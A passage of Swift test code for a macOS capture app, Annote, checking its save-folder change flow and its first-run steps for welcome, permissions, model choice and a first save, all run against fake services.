        check("folder flow: with saved files it asks before using the folder", st.pendingMove == dest && r.model.saveFolder.path == r.root.path)
        check("folder flow: the question names the folder that was picked", st.pendingFolderName == dest.lastPathComponent && Words.Library.moveAskFolder(dest.lastPathComponent).contains(dest.lastPathComponent))
        check("folder flow: asking moved nothing and kept the old log", fm.fileExists(atPath: r.root.appendingPathComponent("my-project/project.json").path) && !fm.fileExists(atPath: dest.path))
        st.pendingMove = nil
        check("folder flow: Cancel leaves everything as it was", r.model.saveFolder.path == r.root.path && r.model.items.count == 1)
        st.chooseSaveFolder(); st.finishFolderChange(move: true)
        check("folder flow: Move files moves the log to the folder", r.model.saveFolder.path == dest.standardizedFileURL.path && r.model.items.count == 1 && fm.fileExists(atPath: dest.appendingPathComponent("my-project/project.json").path) && !fm.fileExists(atPath: r.root.appendingPathComponent("my-project").path))
        check("folder flow: the question is gone after the answer", st.pendingMove == nil)
        check("folder flow: Use default is offered once the folder is not the default", st.canUseDefaultFolder)
    }
    do {   // Leave them.
        let r = Rig(); defer { r.cleanup() }
        await r.model.hotkeyPressed(); await r.settle(); r.model.closeCard(.save)
        let dest = tmp("leave"); defer { try? fm.removeItem(at: dest) }
        let st = SettingsState(model: r.model, recorder: FakeRecorder()); st.pickFolder = { dest }
        st.chooseSaveFolder(); st.finishFolderChange(move: false)
        check("folder flow: Leave them uses the folder and keeps the old files where they were", r.model.saveFolder.path == dest.standardizedFileURL.path && fm.fileExists(atPath: r.root.appendingPathComponent("my-project/project.json").path) && r.model.items.isEmpty)
        check("folder flow: the project name shown in Settings follows the new folder", st.projectName == r.model.activeName && !st.projectName.isEmpty, st.projectName)
    }
    do {   // Nothing saved yet: no question.
        let r = Rig(); defer { r.cleanup() }
        try? fm.removeItem(at: r.root.appendingPathComponent("my-project")); try? fm.removeItem(at: r.root.appendingPathComponent("vault.json")); r.model.reload()
        let dest = tmp("empty"); defer { try? fm.removeItem(at: dest) }
        let st = SettingsState(model: r.model, recorder: FakeRecorder()); st.pickFolder = { dest }
        st.chooseSaveFolder()
        check("folder flow: a log with nothing in it switches at once, with no question", st.pendingMove == nil && r.model.saveFolder.path == dest.standardizedFileURL.path, "\(String(describing: st.pendingMove))")
        check("folder flow: ...and the project name shown follows", st.projectName == r.model.activeName && !st.projectName.isEmpty, st.projectName)
    }
    do {   // Choosing the folder already in use asks nothing and moves nothing.
        let r = Rig(); defer { r.cleanup() }
        await r.model.hotkeyPressed(); await r.settle(); r.model.closeCard(.save)
        let st = SettingsState(model: r.model, recorder: FakeRecorder()); st.pickFolder = { r.root }
        st.chooseSaveFolder()
        check("folder flow: picking the folder already in use asks nothing", st.pendingMove == nil && r.model.saveFolder.path == r.root.path && r.model.items.count == 1)
        st.pickFolder = { r.root.appendingPathComponent("../\(r.root.lastPathComponent)") }; st.chooseSaveFolder()
        check("folder flow: ...even when it is spelled another way", st.pendingMove == nil && r.model.items.count == 1)
    }
    do {   // Use default. The vault is pointed at ~/Annote in memory only: nothing is read or written there.
        let r = Rig(); defer { r.cleanup() }
        let st = SettingsState(model: r.model, recorder: FakeRecorder())
        check("folder flow: the default is ~/Annote", Vault.defaultRoot.path == fm.homeDirectoryForCurrentUser.appendingPathComponent("Annote").path)
        check("folder flow: Use default is offered when the folder is not ~/Annote", st.canUseDefaultFolder)
        r.model.vault.relocate(to: Vault.defaultRoot)
        check("folder flow: ...and not offered when it already is", !st.canUseDefaultFolder)
        r.model.vault.relocate(to: r.root)
        check("folder flow: ...and offered again once it is not", st.canUseDefaultFolder)
    }
    do {   // Use default routes through the same question, and never touches ~/Annote when the answer is Cancel.
        let r = Rig(); defer { r.cleanup() }
        await r.model.hotkeyPressed(); await r.settle(); r.model.closeCard(.save)
        let st = SettingsState(model: r.model, recorder: FakeRecorder())
        let homeHad = fm.fileExists(atPath: Vault.defaultRoot.path)
        st.useDefaultFolder()
        check("folder flow: Use default asks first when there are saved files", st.pendingMove?.standardizedFileURL.path == Vault.defaultRoot.standardizedFileURL.path && r.model.saveFolder.path == r.root.path, "\(String(describing: st.pendingMove))")
        st.pendingMove = nil
        check("folder flow: Cancel after Use default leaves ~/Annote as it was", fm.fileExists(atPath: Vault.defaultRoot.path) == homeHad && r.model.saveFolder.path == r.root.path)
    }
    do {   // A missing folder says so and the way out is a folder that works.
        let r = Rig(); defer { r.cleanup() }
        let ghost = URL(fileURLWithPath: "/Volumes/annote-no-such-drive-\(UUID().uuidString)/Annote")
        r.model.vault.relocate(to: ghost)
        let dest = tmp("rescue"); defer { try? fm.removeItem(at: dest) }
        let st = SettingsState(model: r.model, recorder: FakeRecorder()); st.pickFolder = { dest }
        check("folder flow: a missing folder is reported", r.model.saveFolderMissing)
        st.chooseSaveFolder()
        check("folder flow: choosing another folder gets out of it", !r.model.saveFolderMissing && r.model.saveFolder.path == dest.standardizedFileURL.path, "\(r.model.saveFolder.path)")
    }
    do {   // The words.
        let l = Words.Library.moveAskFolder("My Designs")
        check("folder flow: the question is a sentence with the folder in it", l == "Use My Designs? Move the saved files there?", l)
        check("folder flow: the new words pass the banned words and the budget", Words.everyString.contains(Words.Library.useDefault) && Words.count(l) <= 12, "\(Words.count(l))")
    }
}


// ---------- first run: welcome, permissions, try it (owner, 2026-12-12) ----------
/// Drives `FirstRunFlow` against the fake services: no window, no keyboard, no Screen Recording, no microphone. What these cannot show is
/// whether the real prompts appear and whether a grant needs a relaunch. That stays unverified until a person drives it.
@MainActor func firstRunFlowChecks(_ report: @escaping (String, Bool, String) -> Void) async {
    func ok(_ n: String, _ c: Bool, _ d: String = "") { report("first run flow: " + n, c, d) }
    func fresh() -> (Rig, FirstRunFlow, () -> Int) {
        let r = Rig()
        var closes = 0
        let f = FirstRunFlow(model: r.model)
        f.closeWindow = { closes += 1 }
        return (r, f, { closes })
    }
    /// The welcome's button, the permissions step's Continue, then the model step's Continue: the person is on the try step.
    func toTry(_ f: FirstRunFlow) { f.begin(); f.next(); f.modelNext() }
    /// The hotkey, then the card's Return. `note` empty is Esc: the item stays with "No note".
    func save(_ r: Rig, note: String = "", skip: Bool = false) async {
        r.model.hotkeyPressed(); await r.settle()
        r.model.draft = note
        r.model.closeCard(skip ? .skip : .save)
    }

    // step logic
    do {
        let names = ["My project"]
        ok("a fresh vault opens at the welcome", FirstRun.stepAtLaunch(projectNames: names, itemCount: 0, done: false, saved: nil, granted: true) == .welcome)
        ok("a quit at the permissions step resumes there, not at the video", FirstRun.stepAtLaunch(projectNames: names, itemCount: 0, done: false, saved: .allow, granted: true) == .allow)
        ok("a step kept by an older version (the name) goes to the permissions step", FirstRun.stepAtLaunch(projectNames: names, itemCount: 0, done: false, saved: .name, granted: true) == .allow)
        ok("a retired name step is not first run once the vault is used", FirstRun.stepAtLaunch(projectNames: names, itemCount: 2, done: false, saved: .name, granted: true) == nil)
        ok("a retired name step is not first run once the project is renamed", FirstRun.stepAtLaunch(projectNames: ["Harbor"], itemCount: 0, done: false, saved: .name, granted: true) == nil)
        ok("done wins over the welcome", FirstRun.stepAtLaunch(projectNames: names, itemCount: 0, done: true, saved: nil, granted: true) == nil)
        ok("the welcome window is the large one", FirstRun.size(for: .welcome).width > FirstRun.size(for: .allow).width && FirstRun.size(for: .welcome).height > FirstRun.size(for: .allow).height)
        ok("the permissions and try steps share one width", FirstRun.size(for: .allow).width == FirstRun.size(for: .tryIt).width)
        ok("the permissions step is taller, for its two rows", FirstRun.size(for: .allow).height > FirstRun.size(for: .tryIt).height)
        ok("a quit at the try step resumes there", FirstRun.stepAtLaunch(projectNames: names, itemCount: 0, done: false, saved: .tryIt, granted: true) == .tryIt)
        ok("a quit at the try step with Screen Recording lost goes back to the permissions step", FirstRun.stepAtLaunch(projectNames: names, itemCount: 0, done: false, saved: .tryIt, granted: false) == .allow)
        ok("the permissions step is over once anything is saved", FirstRun.stepAtLaunch(projectNames: names, itemCount: 1, done: false, saved: .allow, granted: false) == nil)
        ok("the try step is over once anything is saved", FirstRun.stepAtLaunch(projectNames: names, itemCount: 1, done: false, saved: .tryIt, granted: true) == nil)
        ok("done wins over a remembered step", FirstRun.stepAtLaunch(projectNames: names, itemCount: 0, done: true, saved: .allow, granted: false) == nil)
        ok("an existing user with a renamed project never sees it", FirstRun.stepAtLaunch(projectNames: ["Harbor"], itemCount: 40, done: false, saved: nil, granted: true) == nil)
        ok("a renamed project and no saved step is not first run", FirstRun.stepAtLaunch(projectNames: ["Harbor"], itemCount: 0, done: false, saved: nil, granted: true) == nil)
        ok("a missing grant does not skip the welcome", FirstRun.stepAtLaunch(projectNames: names, itemCount: 0, done: false, saved: nil, granted: false) == .welcome)
        // The model step (owner, 2026-12-17). It needs no grant, so only the try step is sent back for one.
        ok("a quit at the model step resumes there", FirstRun.stepAtLaunch(projectNames: names, itemCount: 0, done: false, saved: .model, granted: true) == .model)
        ok("a quit at the model step resumes there even with Screen Recording off, because nothing there needs it", FirstRun.stepAtLaunch(projectNames: names, itemCount: 0, done: false, saved: .model, granted: false) == .model)
        ok("the model step is over once anything is saved", FirstRun.stepAtLaunch(projectNames: names, itemCount: 1, done: false, saved: .model, granted: true) == nil)
        ok("done wins over a remembered model step", FirstRun.stepAtLaunch(projectNames: names, itemCount: 0, done: true, saved: .model, granted: true) == nil)
        ok("the model step is the window of three rows: wider than nothing, taller than the permissions step", FirstRun.size(for: .model).width == FirstRun.size(for: .allow).width && FirstRun.size(for: .model).height > FirstRun.size(for: .allow).height)
    }
    // ---- the model step (owner, 2026-12-17) ----
    do {
        // Nothing ready: the step stays, and shows the rows of the Ask pane.
        let (r, f, _) = fresh(); defer { r.cleanup() }
        r.model.models.apple = AppleModel(reader: { .notEnabled })
        f.begin(); f.next()
        ok("model: Continue on the permissions step goes to it, with no wait", f.step == .model, "\(f.step)")
        ok("model: it has not looked yet, so it draws no rows", !f.lookedAtModels)
        await f.modelStepOpened()
        ok("model: it looked once when it opened", f.lookedAtModels)
        ok("model: with nothing ready it stays", f.step == .model && !f.modelReady && !f.finished, "\(f.step)")
        ok("model: it shows the same rows as the Ask pane", f.modelRows == r.model.models.rows && f.modelRows.map(\.runtime) == [.apple, .ollama], "\(f.modelRows.map(\.runtime))")
        ok("model: it watches nothing, so no one is polled while they read it", r.sched.pending[FirstRunFlow.watchKey] == nil)
    }
    do {
        // A model is already ready (Apple's, on a Mac that has it on): nothing to choose, so the step moves on by itself.
        let (r, f, _) = fresh(); defer { r.cleanup() }
        r.model.models.apple = AppleModel(reader: { .ready(contextTokens: 4096) })
        f.begin(); f.next()
        await f.modelStepOpened()
        ok("model: with one ready it goes on to the try step by itself", f.step == .tryIt && !f.finished, "\(f.step)")
        ok("model: and the try step is what is remembered", r.defaults.string(forKey: FirstRun.stepKey) == "tryIt")
    }
    do {
        // Skip and Continue are the same: both go on, and neither chooses anything.
        let (r, f, _) = fresh(); defer { r.cleanup() }
        r.model.models.apple = AppleModel(reader: { .notEnabled })
        let before = r.model.models.preference
        f.begin(); f.next(); await f.modelStepOpened()
        f.modelNext()
        ok("model: Skip and Continue go to the try step", f.step == .tryIt && !f.finished, "\(f.step)")
        ok("model: neither chose a source", r.model.models.preference == before)
    }
    do {
        // Something saved while the step was up (the shortcut is live): first run is over, with no payoff card.
        let (r, f, closes) = fresh(); defer { r.cleanup() }
        r.model.models.apple = AppleModel(reader: { .notEnabled })
        f.begin(); f.next(); await f.modelStepOpened()
        r.model.hotkeyPressed(); await r.settle(); r.model.closeCard(.skip)
        f.modelNext()
        ok("model: an item saved meanwhile ends first run at Continue", f.finished && closes() == 1, "\(f.step) finished \(f.finished)")
    }
    do {
        // A press chooses the source and does its step. Ollama running with no model needs the Library's sheet, so it opens Settings.
        let (r, f, _) = fresh(); defer { r.cleanup() }
        var settings = 0
        f.openSettings = { settings += 1 }
        let server = FakeModelServer(); server.tags = .success(#"{"models":[]}"#); server.plug(into: r.model.models)
        r.model.models.apple = AppleModel(reader: { .unsupportedMacOS })
        f.begin(); f.next(); await f.modelStepOpened()
        guard let row = f.modelRows.first(where: { $0.step == .getModel }) else { ok("model: Ollama with no model has a Get a model row", false, "\(f.modelRows)"); return }
        await f.pressModel(row)
        ok("model: Get a model opens Settings, where the sheet is", settings == 1 && r.model.models.showGetModel)
        ok("model: and it chose that source", r.model.models.preference == ModelPreference.ollama)
        ok("model: and downloaded nothing", server.sent.allSatisfy { $0.path != "/api/pull" } && r.model.models.download == .idle, "\(server.sent.map(\.path))")
        ok("model: and stayed on the step", f.step == .model && !f.finished)
    }
    do {
        // A press on Turn on opens the Apple Intelligence pane and nothing else.
        let (r, f, _) = fresh(); defer { r.cleanup() }
        var opened: [URL] = []
        r.model.models.openURL = { opened.append($0) }
        r.model.models.apple = AppleModel(reader: { .notEnabled })
        f.begin(); f.next(); await f.modelStepOpened()
        guard let row = f.modelRows.first(where: { $0.step == .turnOn }) else { ok("model: Apple off has a Turn on row", false); return }
        await f.pressModel(row)
        ok("model: Turn on opens Apple's pane and no website", opened == [ModelHub.appleIntelligencePane!].compactMap { $0 }, "\(opened)")
        ok("model: and chose Apple", r.model.models.preference == ModelPreference.apple)
    }
    do {
        // A press from any other step does nothing, so a late tap after the step has gone cannot choose a source.
        let (r, f, _) = fresh(); defer { r.cleanup() }
        r.model.models.apple = AppleModel(reader: { .notEnabled })
        f.begin(); f.next(); await f.modelStepOpened()
        let row = f.modelRows[0]
        f.modelNext()
        let was = r.model.models.preference
        await f.pressModel(row)
        ok("model: a press after the step has gone changes nothing", r.model.models.preference == was && f.step == .tryIt)
    }
    // the welcome, then the permissions step. There is no name step and nothing is renamed.
    do {
        let r = Rig(); defer { r.cleanup() }
        var closes = 0, sizes: [FirstRun.Step] = []
        let f = FirstRunFlow(model: r.model, step: .welcome)
        f.closeWindow = { closes += 1 }; f.stepChanged = { sizes.append($0) }
        ok("the welcome starts at the welcome", f.step == .welcome && !f.finished)
        f.next()
        ok("Continue does nothing on the welcome", f.step == .welcome)
        f.begin()
        ok("Get started goes to the permissions step", f.step == .allow && !f.finished && closes == 0, "\(f.step)")
        ok("Get started renames nothing: the project stays My project", r.model.activeName == "My project", r.model.activeName)
        ok("the permissions step is remembered, so a quit does not replay the video", r.defaults.string(forKey: FirstRun.stepKey) == "allow")
        ok("the real model resumes there", FirstRun.stepAtLaunch(r.model) == .allow)
        ok("the window was told about the change once", sizes == [.allow], "\(sizes)")
        f.begin()
        ok("Get started twice does nothing more", f.step == .allow && sizes == [.allow])
        f.next()
        ok("Continue goes to the model step", f.step == .model && sizes == [.allow, .model], "\(sizes)")
        ok("the model step is remembered", r.defaults.string(forKey: FirstRun.stepKey) == "model")
        f.modelNext()
        ok("the model step's Continue goes to the try step", f.step == .tryIt && sizes == [.allow, .model, .tryIt], "\(sizes)")
        ok("the try step is remembered", r.defaults.string(forKey: FirstRun.stepKey) == "tryIt")
        ok("first run is not done yet", !f.finished && !r.defaults.bool(forKey: FirstRun.doneKey))
    }
    do {
        // Esc and the close button on the welcome end first run for good and save nothing.
        let r = Rig(); defer { r.cleanup() }
        var closes = 0
        let f = FirstRunFlow(model: r.model, step: .welcome)
        f.closeWindow = { closes += 1 }
        f.skip()
        ok("Esc on the welcome ends first run", f.finished && r.defaults.bool(forKey: FirstRun.doneKey) && closes == 1)
        ok("Esc on the welcome saves nothing and keeps the name", r.model.items.isEmpty && r.model.activeName == "My project")
        ok("it is not shown again", FirstRun.stepAtLaunch(r.model) == nil)
    }
    do {
        let r = Rig(); defer { r.cleanup() }
        let f = FirstRunFlow(model: r.model, step: .welcome)
        f.windowClosed()
        ok("the close button on the welcome ends first run", f.finished && r.defaults.bool(forKey: FirstRun.doneKey) && r.model.activeName == "My project")
    }
    do {
        // The shortcut is live from the first second. A save while the video is up is not the lesson, and it must not end first run.
        let r = Rig(); defer { r.cleanup() }
        let f = FirstRunFlow(model: r.model, step: .welcome)
        r.model.hotkeyPressed(); await r.settle(); r.model.closeCard(.save)
        ok("a save on the welcome does not end first run", !f.finished && f.step == .welcome && r.model.items.count == 1)
        ok("a save on the welcome opens no Timeline", r.model.view != .panel, "\(r.model.view)")
        f.begin()
        ok("Get started after a save ends it with no payoff", f.finished && r.model.view != .panel)
    }
    do {
        // The video is a file inside the app. With no bundle there is no file, and the welcome must still build.
        let empty = Bundle(path: NSTemporaryDirectory()) ?? Bundle()
        ok("no bundle: no video file", WelcomeMedia.videoURL(in: empty) == nil)
        ok("no bundle: no poster file", WelcomeMedia.posterURL(in: empty) == nil)
        ok("the stage keeps the video's 16:10 shape", abs(WelcomeMedia.aspect - 1.6) < 0.001)
        let r = Rig(); defer { r.cleanup() }
        let host = NSHostingView(rootView: FirstRunView(model: r.model, flow: FirstRunFlow(model: r.model, step: .welcome), openSettings: {}))
        host.frame = NSRect(origin: .zero, size: FirstRun.size(for: .welcome)); host.layoutSubtreeIfNeeded()
        ok("the welcome view lays out at its window size", host.fittingSize.width > 0 && host.fittingSize.height > 0, "\(host.fittingSize)")
        let r2 = Rig(); defer { r2.cleanup() }
        r2.cap.hasPermission = false
        let host2 = NSHostingView(rootView: FirstRunView(model: r2.model, flow: FirstRunFlow(model: r2.model, step: .allow), openSettings: {}))
        host2.frame = NSRect(origin: .zero, size: FirstRun.size(for: .allow)); host2.layoutSubtreeIfNeeded()
        ok("the permissions view lays out at its window size", host2.fittingSize.width > 0 && host2.fittingSize.height <= FirstRun.size(for: .allow).height, "\(host2.fittingSize)")
    }
    // the welcome's words
    do {
        let fixed = Words.welcomeFixed
        let count = fixed.reduce(0) { $0 + Words.count($1) }
        ok("welcome words: counted as a state of the budget list", Words.budgets.contains { $0.state.hasPrefix("first-run window, welcome") && $0.strings == fixed })
        ok("welcome words: inside 70", count <= 70, "\(count)")
        ok("welcome words: every string passes the banned-word list", fixed.allSatisfy { Words.everyString.contains($0) })
        ok("welcome words: the video label is held to the banned list too", Words.everyString.contains(Words.welcomeVideoLabel))
        ok("welcome words: no em dash, middot, exclamation mark or symbol", (fixed + [Words.welcomeVideoLabel]).allSatisfy { s in !["—", "·", "!", "✓", "●"].contains { s.contains($0) } })
        ok("welcome words: three use cases", Words.welcomeUses.count == 3)
        ok("welcome words: they are labelled as examples", Words.welcomeExamples == "Example uses" && fixed.contains(Words.welcomeExamples))
        ok("welcome words: no use names a tool or a job title", !Words.welcomeUses.contains { u in ["claude", "cursor", "designer", "case stud"].contains { (u.head + u.line).lowercased().contains($0) } })
        ok("welcome words: names no cloud service the app does not use", !Words.welcomePrivate.lowercased().contains("icloud"))
    }

    // ---- the permissions step ----
    do {
        // Everything is already on: nothing to ask, so the step is skipped.
        let (r, f, _) = fresh(); defer { r.cleanup() }
        r.voice.isGranted = true
        f.begin()
        ok("permissions: everything already on skips the step", f.step == .tryIt, "\(f.step)")
        ok("permissions: and watches nothing", r.sched.pending[FirstRunFlow.watchKey] == nil)
    }
    do {
        // A build with no usage strings has no voice row, and must not wait for one.
        let (r, f, _) = fresh(); defer { r.cleanup() }
        r.voice.isAvailable = false
        f.begin()
        ok("permissions: no voice row without usage strings, and Screen Recording on skips the step", !f.voiceAvailable && f.step == .tryIt, "\(f.step)")
    }
    do {
        let (r, f, _) = fresh(); defer { r.cleanup() }
        QuietWindows.resetOpened()
        r.cap.hasPermission = false
        f.begin()
        ok("permissions: Screen Recording off shows the step", f.step == .allow, "\(f.step)")
        ok("permissions: it is remembered", r.defaults.string(forKey: FirstRun.stepKey) == "allow")
        ok("permissions: the grants are watched", r.sched.pending[FirstRunFlow.watchKey] != nil)
        ok("permissions: nothing is asked until a button is pressed", r.cap.requested == 0 && r.voice.requests == 0, "\(r.cap.requested) \(r.voice.requests)")
        ok("permissions: the real model resumes there", FirstRun.stepAtLaunch(r.model) == .allow)
        ok("permissions: the Screen Recording button asks", !f.screenOpensSettings && !f.screenGranted)
        // the first press asks macOS
        f.allow()
        ok("permissions: the first press asks macOS once", r.cap.requested == 1 && f.asked && r.model.screenAsked, "\(r.cap.requested)")
        ok("permissions: it does not open System Settings the first time", !QuietWindows.wouldHaveOpened.contains { $0 == SettingsLogic.screenRecordingPane })
        ok("permissions: the button now says Reset and allow", f.screenOpensSettings)
        // macOS does not prompt twice, and an entry left by an update would stay off, so a later press clears this app's own entry and asks again
        f.allow()
        ok("permissions: a later press resets this app's entry and asks again (owner, 2026-12-12)", r.cap.resets == 2 && r.cap.requested == 2, "\(r.cap.resets) \(r.cap.requested)")
        ok("permissions: a later press does not open System Settings", !QuietWindows.wouldHaveOpened.contains { $0 == SettingsLogic.screenRecordingPane })
        // still off: the timer keeps watching and the step stays
        r.sched.fire(FirstRunFlow.watchKey)
        ok("permissions: still off keeps the step and keeps watching", f.step == .allow && !f.finished && r.sched.pending[FirstRunFlow.watchKey] != nil)
        // granted: the row follows, the step waits for Continue
        r.cap.hasPermission = true
        r.sched.fire(FirstRunFlow.watchKey)
        ok("permissions: a grant redraws the row and does not move the step", f.step == .allow && f.screenGranted && !f.finished, "\(f.step)")
        ok("permissions: it keeps watching, because the voice row may still change", r.sched.pending[FirstRunFlow.watchKey] != nil)
        f.next()
        ok("permissions: Continue goes to the model step and stops the watch", f.step == .model && r.sched.pending[FirstRunFlow.watchKey] == nil)
        f.modelNext()
        await save(r, note: "after the grant")
        ok("permissions: the save after the grant ends first run with the Timeline", f.finished && r.model.view == .panel, "\(r.model.view)")
    }
    do {
        // Continue never waits for a grant: a person can say no to both.
        let (r, f, _) = fresh(); defer { r.cleanup() }
        r.cap.hasPermission = false
        f.begin(); f.next()
        ok("permissions: Continue works with nothing allowed", f.step == .model && !f.finished)
        ok("permissions: and asked nothing", r.cap.requested == 0 && r.voice.requests == 0)
    }
    do {
        // the voice row: Speech Recognition and Microphone together
        let (r, f, _) = fresh(); defer { r.cleanup() }
        f.begin()
        ok("voice: the step shows with voice off", f.step == .allow && f.voiceAvailable && !f.voiceGranted)
        await f.allowVoice()
        ok("voice: the first press asks macOS once", r.voice.requests == 1 && f.askedVoice && f.voiceGranted, "\(r.voice.requests)")
        await f.allowVoice()
        ok("voice: once granted, a press asks nothing", r.voice.requests == 1)
    }
    do {
        let (r, f, _) = fresh(); defer { r.cleanup() }
        r.voice.refuse = true
        QuietWindows.resetOpened()
        f.begin(); await f.allowVoice()
        ok("voice: a refusal is shown", f.voiceRefused && !f.voiceGranted && r.voice.requests == 1)
        ok("voice: a refusal opens nothing by itself", QuietWindows.wouldHaveOpened.isEmpty)
        await f.allowVoice()
        ok("voice: the next press opens the pane and never asks again", r.voice.requests == 1 && QuietWindows.wouldHaveOpened.contains { $0 == SettingsLogic.privacyPane("Privacy_Microphone") })
        f.next()
        ok("voice: a refusal does not stop Continue", f.step == .model)
    }
    do {
        // Screen Recording is asked once per version, not on every failed save.
        let (r, f, _) = fresh(); defer { r.cleanup() }
        r.cap.hasPermission = false
        toTry(f)
        r.model.hotkeyPressed(); await r.settle()
        ok("once: the first save with no grant asks macOS", r.cap.requested == 1 && r.model.view == .error(.screenOff), "\(r.cap.requested)")
        r.model.dismissError()
        r.model.hotkeyPressed(); await r.settle()
        ok("once: the second save with no grant does not ask again", r.cap.requested == 1 && r.model.view == .error(.screenOff), "\(r.cap.requested)")
        ok("once: the error offers Reset and allow, which acts at every press", IslandError.screenOff.fix == Words.resetScreen)
        r.defaults.set("0.0.1", forKey: "screenAskedVersion")
        ok("once: a new version of the app may ask once more", !r.model.screenAsked)
        r.model.dismissError(); r.model.hotkeyPressed(); await r.settle()
        ok("once: and does, one time", r.cap.requested == 2 && r.model.screenAsked, "\(r.cap.requested)")
    }
    do {
        // The press in first run counts as the one ask, so a failed save right after it does not ask a second time.
        let (r, f, _) = fresh(); defer { r.cleanup() }
        r.cap.hasPermission = false
        f.begin(); f.allow()
        toTry(f)
        r.model.hotkeyPressed(); await r.settle()
        ok("once: the first run press and a failed save ask once between them", r.cap.requested == 1, "\(r.cap.requested)")
    }
    do {
        let (r, f, closes) = fresh(); defer { r.cleanup() }
        r.cap.hasPermission = false; f.begin()
        f.skip()
        ok("permissions: Skip and Esc never ask macOS", r.cap.requested == 0 && r.voice.requests == 0, "\(r.cap.requested)")
        ok("permissions: Skip ends it and saves nothing", f.finished && closes() == 1 && r.model.items.isEmpty)
        ok("permissions: Skip stops the watch", r.sched.pending[FirstRunFlow.watchKey] == nil)
        ok("permissions: Skip opens no panel", r.model.view == .collapsed, "\(r.model.view)")
    }
    do {
        let (r, f, _) = fresh(); defer { r.cleanup() }
        r.cap.hasPermission = false; f.begin(); f.windowClosed()
        ok("permissions: the close button ends it for good", f.finished && r.defaults.bool(forKey: FirstRun.doneKey))
        ok("permissions: the close button stops the watch", r.sched.pending[FirstRunFlow.watchKey] == nil)
        ok("permissions: the close button never asks macOS", r.cap.requested == 0 && r.voice.requests == 0)
    }
    do {
        // The grant lands and the person presses the shortcut before the timer has looked.
        let (r, f, _) = fresh(); defer { r.cleanup() }
        r.cap.hasPermission = false; f.begin()
        r.cap.hasPermission = true
        await save(r, note: "fast")
        ok("permissions: a save that beat the timer still ends it", f.finished && r.model.items.count == 1)
        ok("permissions: and still opens the Timeline", r.model.view == .panel, "\(r.model.view)")
    }
    do {
        // A card is open when the timer ticks: the step waits for the card, and the card closing ends first run with the Timeline.
        let (r, f, _) = fresh(); defer { r.cleanup() }
        r.cap.hasPermission = false; f.begin()
        r.cap.hasPermission = true; r.model.hotkeyPressed(); await r.settle()
        ok("permissions: setup, the card is open and the step is still the permissions step", r.model.view == .card && f.step == .allow, "\(r.model.view) \(f.step)")
        r.sched.fire(FirstRunFlow.watchKey)
        ok("permissions: a tick with a card open leaves it be", f.step == .allow && !f.finished && r.model.view == .card, "\(f.step) \(f.finished) \(r.model.view)")
        r.model.draft = "kept"; r.model.closeCard(.save)
        ok("permissions: the card closing ends it with the Timeline", f.finished && r.model.view == .panel, "\(r.model.view)")
        ok("permissions: the note is kept", r.model.items.first?.note == "kept")
    }
    do {
        // Something was saved with no card open (from the panel's field or the Library) while the step was up: nothing left to teach.
        let (r, f, closes) = fresh(); defer { r.cleanup() }
        r.cap.hasPermission = false; f.begin()
        _ = r.model.addNote("from the library", to: r.model.activeProject)
        r.sched.fire(FirstRunFlow.watchKey)
        ok("permissions: a save made elsewhere ends it quietly", f.finished && closes() == 1 && r.model.view != .panel, "\(f.finished) \(r.model.view)")
    }
    do {
        // Opening on the step (a relaunch) arms the watch.
        let r = Rig(); defer { r.cleanup() }
        r.cap.hasPermission = false
        let f = FirstRunFlow(model: r.model, step: .allow)
        ok("permissions: opening on the step watches the grants", r.sched.pending[FirstRunFlow.watchKey] != nil)
        r.cap.hasPermission = true; r.sched.fire(FirstRunFlow.watchKey)
        ok("permissions: a grant updates the row", f.screenGranted && f.step == .allow)
    }

    // ---- the try step, with the Timeline as the payoff ----
    do {
        let (r, f, closes) = fresh(); defer { r.cleanup() }
        toTry(f); await save(r, note: "Single page beats three steps")
        ok("the first closed card ends first run", f.finished && r.defaults.bool(forKey: FirstRun.doneKey))
        ok("the window closes once", closes() == 1, "\(closes())")
        ok("the remembered step is cleared", r.defaults.string(forKey: FirstRun.stepKey) == nil)
        ok("the Timeline opens", r.model.view == .panel && r.model.tab == .timeline, "\(r.model.view)")
        ok("the note is in the log", r.model.items.first?.note == "Single page beats three steps")
        ok("the panel does not take the keyboard", !KeyRule.allowsKey(view: r.model.view, cardHasKeyboard: false, userClicked: false))
        ok("nothing was invented: one item", r.model.items.count == 1, "\(r.model.items.count)")
        ok("Annote did not read the clipboard", r.clip.reads == 0, "\(r.clip.reads)")
    }
    // Esc on the card still counts: the item is saved with no note
    do {
        let (r, f, _) = fresh(); defer { r.cleanup() }
        toTry(f); await save(r, note: "typed then dropped", skip: true)
        ok("Esc ends it too", f.finished)
        ok("Esc keeps the item and drops the note", r.model.items.count == 1 && r.model.items.first?.note.isEmpty == true)
    }
    // ⌘Return and the idle timer end it as well
    do {
        let (r, f, _) = fresh(); defer { r.cleanup() }
        toTry(f); r.model.hotkeyPressed(); await r.settle(); r.model.draft = "x"; r.model.closeCard(.save, copy: true)
        ok("Return and Copy ends it", f.finished && r.model.items.count == 1)
    }
    do {
        let (r, f, _) = fresh(); defer { r.cleanup() }
        // The idle timer no longer closes the card (owner, 2026-12-12): it hands the keyboard back and the card stays, so first run keeps waiting.
        toTry(f); r.model.hotkeyPressed(); await r.settle(); r.model.cardClicked(); r.model.draftChanged(); r.sched.fire("idle")
        ok("the idle timeout does not end it: the card stays and only the keyboard goes back", !f.finished && r.model.view == .card && !r.model.cardHasKeyboard && r.model.items.count == 1, "\(r.model.view) \(f.finished)")
        r.model.closeCard(.skip)
        ok("closing that card ends it", f.finished)
    }
    // Undo does not end the try step
    do {
        let (r, f, _) = fresh(); defer { r.cleanup() }
        toTry(f); r.model.hotkeyPressed(); await r.settle(); r.model.deleteCardItem()
        ok("Delete keeps the try step waiting", f.step == .tryIt && !f.finished)
        ok("Delete removed the item", r.model.items.isEmpty)
        await save(r, note: "again")
        ok("the next save ends it", f.finished)
    }
    // nothing saved: stays on the try step
    do {
        let (r, f, closes) = fresh(); defer { r.cleanup() }
        toTry(f); r.cap.hasPermission = false
        r.model.hotkeyPressed(); await r.settle()
        ok("no Screen Recording: the grant is asked for", r.cap.requested == 1, "\(r.cap.requested)")
        ok("no Screen Recording: the error shows", r.model.view == .error(.screenOff), "\(r.model.view)")
        ok("no Screen Recording: the try step keeps waiting", f.step == .tryIt && !f.finished && closes() == 0)
        r.cap.hasPermission = true; r.cap.outcome = .cancelled
        r.model.hotkeyPressed(); await r.settle()
        ok("a cancelled selection keeps waiting", !f.finished && r.model.items.isEmpty)
        r.cap.outcome = .failed
        r.model.hotkeyPressed(); await r.settle()
        ok("a failed capture keeps waiting", !f.finished && r.model.items.isEmpty)
        r.cap.outcome = .noPermission
        r.model.hotkeyPressed(); await r.settle()
